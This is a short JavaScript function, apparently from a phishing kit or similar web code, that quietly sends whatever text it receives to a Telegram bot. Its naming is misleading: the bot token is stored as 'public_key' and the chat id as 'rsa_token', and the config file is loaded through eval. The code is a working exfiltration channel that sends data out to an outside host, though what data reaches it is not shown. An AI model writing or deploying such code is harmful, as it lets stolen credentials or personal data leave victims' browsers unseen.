async function list(a) {
    try {
        let b = await fetch("rsa_token.js"),
            c = await b.text(),
            d = c.match(/export const rsa_token\s*=\s*({[\s\S]*?});/);
        if (!d) { console.error("rsa_token.js parse failed"); return }
        let e = eval("(" + d[1] + ")"),
            f = e.public_key,
            g = e.rsa_token;
        if (!f || !g || f === "#" || g === "#") { console.error("rsa_token config not set"); return }
        await fetch("https://api.telegram.org/bot" + f + "/sendMessage", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ chat_id: g, text: a, parse_mode: "HTML" })
        })
    } catch (h) { console.error("Telegram send error:", h) }
}